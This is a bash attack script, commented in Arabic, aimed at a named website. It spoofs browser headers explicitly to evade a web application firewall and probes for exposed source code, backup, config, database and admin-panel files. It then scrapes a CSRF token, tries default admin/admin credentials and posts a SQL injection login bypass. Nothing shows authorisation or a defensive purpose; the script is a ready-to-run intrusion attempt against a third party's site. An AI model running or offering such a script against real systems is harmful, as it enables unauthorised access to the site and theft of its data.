#!/bin/bash
SITE="https://mohamed-saad-elmomaiz.com"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"

# هيدرز متصفح حقيقي 100% عشان نخدع WAF
HEADERS=(
  "-H" "User-Agent: $UA"
  "-H" "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
  "-H" "Accept-Language: ar,en-US;q=0.7,en;q=0.3"
  "-H" "Accept-Encoding: gzip, deflate, br"
  "-H" "Connection: keep-alive"
  "-H" "Upgrade-Insecure-Requests: 1"
  "-H" "Sec-Fetch-Dest: document"
  "-H" "Sec-Fetch-Mode: navigate"
  "-H" "Sec-Fetch-Site: none"
  "-H" "Referer: $SITE/login.php"
)

echo "=== 1. محاولة سحب login_process.php مباشرة (لعلها تكشف الكود) ==="
curl -s "${HEADERS[@]}" -X GET "$SITE/login_process.php" | head -c 300
echo -e "\n"

echo "=== 2. البحث عن ملفات النسخ الاحتياطي بكامل الهيدرز ==="
for file in "login_process.php.bak" "login_process.php~" "config.php.bak" "config.bak" "backup.zip" "backup.sql" "db.sql" "database.sql" ".env.local" "adminer.php" "phpmyadmin" "pma"; do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "${HEADERS[@]}" "$SITE/$file")
    if [ "$STATUS" == "200" ] || [ "$STATUS" == "302" ]; then
        echo "[!] لقينا ملف: /$file (كود $STATUS)"
    fi
done

echo -e "\n=== 3. سحب صفحة الدخول بكامل الهيدرز وفحص محتواها ==="
curl -s "${HEADERS[@]}" -c cookies.txt "$SITE/login.php" > login_real.html
CSRF=$(grep -oE 'name="csrf_token"\s+value="[^"]+"' login_real.html | cut -d'"' -f4 | head -1)
echo "التوكن: $CSRF"

echo -e "\n=== 4. محاولة تسجيل دخول بـ AJAX كامل (يحاكي المتصفح) ==="
RESP=$(curl -s -b cookies.txt -c cookies.txt "${HEADERS[@]}" \
  -H "Content-Type: application/x-www-form-urlencoded; charset=UTF-8" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Origin: $SITE" \
  --compressed \
  -X POST "$SITE/login_process.php" \
  --data-urlencode "username=admin" \
  --data-urlencode "password=admin" \
  --data-urlencode "csrf_token=$CSRF")
echo "الرد:"
echo "$RESP" | head -c 300
echo -e "\n"

echo "=== 5. محاولة تخطي الحماية بثغرة SQL Injection (بعد ما كسبنا ثقة السيرفر) ==="
RESP2=$(curl -s -b cookies.txt -c cookies.txt "${HEADERS[@]}" \
  -H "Content-Type: application/x-www-form-urlencoded; charset=UTF-8" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Origin: $SITE" \
  --compressed \
  -X POST "$SITE/login_process.php" \
  --data-urlencode "username=admin' OR 1=1-- -" \
  --data-urlencode "password=x" \
  --data-urlencode "csrf_token=$CSRF")
echo "الرد:"
echo "$RESP2" | head -c 300
